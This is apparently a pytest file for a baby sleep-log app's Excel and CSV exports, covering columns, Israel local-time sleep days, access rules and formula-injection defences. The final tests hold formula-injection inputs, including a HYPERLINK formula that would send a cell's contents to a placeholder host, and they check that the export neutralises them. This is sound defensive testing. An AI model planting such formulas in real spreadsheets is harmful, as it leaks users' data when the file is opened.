"""Excel export of the sleep log."""

import csv
import io
from datetime import datetime, timedelta

from openpyxl import load_workbook


def _add(client, world, start, end, notes=None):
    body = {"start_at": start, "end_at": end, "notes": notes}
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    return r.json()["id"]


def _export(client, world, headers):
    return client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx", headers=headers)


def test_export_contents(client, world):
    # 23:30 UTC = 01:30 next day in Israel (winter, UTC+2): local dates must be used.
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:30:00+00:00")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments", json={"body": "General"}, headers=world.dad
    )

    r = _export(client, world, world.mom)
    assert r.status_code == 200
    assert r.headers["content-type"].startswith(
        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
    )
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]

    wb = load_workbook(io.BytesIO(r.content))
    assert wb.sheetnames == ["Sleep log", "Daily totals", "Comments"]

    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][:6] == (
        "Sleep day",
        "Night or nap",
        "Fell asleep",
        "Woke up",
        "Duration",
        "Minutes",
    )
    first = log[1]
    # 01:30 local belongs to the night of 31 Oct (the sleep day, #14).
    assert first[0] == datetime(2026, 10, 31) and first[1] == "night"
    assert first[2] == datetime(2026, 11, 1, 1, 30)  # Israel local time, no tz
    assert first[3] == datetime(2026, 11, 1, 7, 0)
    assert first[5] == 330
    assert first[4] == timedelta(minutes=330)  # shown as 5:30 in Excel
    assert first[7] == "woke once" and first[8] == "mom" and first[9] == 1
    assert log[2][0] == datetime(2026, 11, 1) and log[2][1] == "nap"
    assert len(log) == 3

    totals = list(wb["Daily totals"].iter_rows(values_only=True))
    # Per sleep day: the 01:30 night sleep counts for 31 Oct, the nap for 1 Nov.
    assert [(t[0], t[1], t[5]) for t in totals[1:]] == [
        (datetime(2026, 10, 31), 1, 330.0),
        (datetime(2026, 11, 1), 1, 90.0),
    ]

    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert [(c[1], c[3]) for c in comments[1:]] == [
        ("consultant", "Great night"),
        ("dad", "General"),
    ]
    assert comments[2][2] == "general note"


def test_export_ongoing_sleep_and_empty_log(client, world):
    r = _export(client, world, world.mom)
    wb = load_workbook(io.BytesIO(r.content))
    assert wb["Sleep log"].max_row == 1  # headers only
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    row = next(wb["Sleep log"].iter_rows(min_row=2, values_only=True))
    assert row[3] == "still asleep" and row[5] is None


def test_export_access(client, world):
    assert _export(client, world, world.consultant).status_code == 200
    assert _export(client, world, world.stranger).status_code == 404
    assert client.get(f"/api/babies/{world.baby_id}/sleep/export.xlsx").status_code == 401


def test_export_has_where_and_how_columns(client, world):
    """The two tags of #21 are the last columns of the sleep sheet; empty when not said."""
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:00+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    _add(client, world, "2026-11-01T12:00:00+00:00", "2026-11-01T13:00:00+00:00")

    wb = load_workbook(io.BytesIO(_export(client, world, world.consultant).content))
    log = list(wb["Sleep log"].iter_rows(values_only=True))
    assert log[0][-2:] == ("Fell asleep where", "Fell asleep how")
    # Existing columns keep their places (Notes is still the 8th).
    assert log[0][7] == "Notes"
    assert log[1][-2:] == ("stroller", "on their own")
    assert log[2][-2:] == (None, None)


# ---------- CSV export (#38) and text that looks like a formula (#47) ----------


def _csv_rows(client, world, headers):
    r = client.get(f"/api/babies/{world.baby_id}/sleep/export.csv", headers=headers)
    assert r.status_code == 200, r.text
    assert r.headers["content-type"].startswith("text/csv")
    assert 'filename="Gili-sleep-log-' in r.headers["content-disposition"]
    # A byte order mark, so Excel opens Hebrew notes as UTF-8.
    assert r.content.startswith(b"\xef\xbb\xbf")
    return list(csv.reader(io.StringIO(r.content.decode("utf-8-sig"))))


def test_csv_export_has_the_sleep_log_sheet(client, world):
    """The same columns and rows as the Excel "Sleep log" sheet, as plain text."""
    night = _add(
        client, world, "2026-10-31T23:30:00+00:00", "2026-11-01T05:00:00+00:00", "woke once"
    )
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": "Great night", "sleep_session_id": night},
        headers=world.consultant,
    )
    body = {
        "start_at": "2026-11-01T08:00:00+00:00",
        "end_at": "2026-11-01T09:30:20+00:00",
        "fell_asleep_where": "stroller",
        "fell_asleep_how": "on_their_own",
        "notes": "שינה בעגלה",
    }
    r = client.post(f"/api/babies/{world.baby_id}/sleep", json=body, headers=world.mom)
    assert r.status_code == 201, r.text
    client.post(f"/api/babies/{world.baby_id}/sleep/start", headers=world.mom)

    rows = _csv_rows(client, world, world.consultant)
    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    assert tuple(rows[0]) == next(wb["Sleep log"].iter_rows(values_only=True))
    assert rows[1] == [
        "2026-10-31",
        "night",
        "2026-11-01 01:30",
        "2026-11-01 07:00",
        "5:30",
        "330",
        "manual",
        "woke once",
        "mom",
        "1",
        "",
        "",
    ]
    nap = rows[2]
    assert nap[3:6] == ["2026-11-01 11:30", "1:30", "90.3"]  # seconds kept in the minutes
    assert nap[7] == "שינה בעגלה" and nap[-2:] == ["stroller", "on their own"]
    running = rows[3]
    assert running[3] == "still asleep" and running[4:6] == ["", ""] and running[6] == "button"
    assert len(rows) == 4


def test_csv_export_access(client, world):
    url = f"/api/babies/{world.baby_id}/sleep/export.csv"
    assert client.get(url, headers=world.consultant).status_code == 200
    assert client.get(url, headers=world.stranger).status_code == 404
    assert client.get(url).status_code == 401


FORMULA_TEXTS = ["=1+1", "+972 50", "-5 min", "@SUM(A1)", "\t=1", "\r=1"]


def test_csv_export_never_starts_a_cell_with_a_formula(client, world):
    """Text typed by members can't become a live formula when the CSV is opened in a
    spreadsheet: a leading = + - @ (or tab / carriage return) gets an apostrophe."""
    for i, text in enumerate(FORMULA_TEXTS):
        _add(
            client,
            world,
            f"2026-11-0{i + 1}T08:00:00+00:00",
            f"2026-11-0{i + 1}T09:00:00+00:00",
            text,
        )
    rows = _csv_rows(client, world, world.mom)
    assert [r[7] for r in rows[1:]] == ["'" + t for t in FORMULA_TEXTS]


def test_export_never_writes_formulas(client, world):
    """#47: notes, comments and names reach Excel as text, never as formulas."""
    _add(client, world, "2026-11-01T08:00:00+00:00", "2026-11-01T09:00:00+00:00", "=1+1")
    client.post(
        f"/api/babies/{world.baby_id}/comments",
        json={"body": '=HYPERLINK("https://example.invalid/?d="&B2,"Open notes")'},
        headers=world.consultant,
    )
    r = client.patch("/api/me", json={"display_name": "=2*21"}, headers=world.dad)
    assert r.status_code == 200, r.text
    client.post(f"/api/babies/{world.baby_id}/comments", json={"body": "hi"}, headers=world.dad)

    wb = load_workbook(io.BytesIO(_export(client, world, world.mom).content))
    formulas = [
        (ws.title, c.coordinate)
        for ws in wb
        for row in ws.iter_rows()
        for c in row
        if c.data_type == "f"
    ]
    assert formulas == []
    # Shown exactly as typed.
    assert wb["Sleep log"]["H2"].value == "=1+1"
    comments = list(wb["Comments"].iter_rows(values_only=True))
    assert comments[1][3].startswith("=HYPERLINK(")
    assert comments[2][1] == "=2*21"
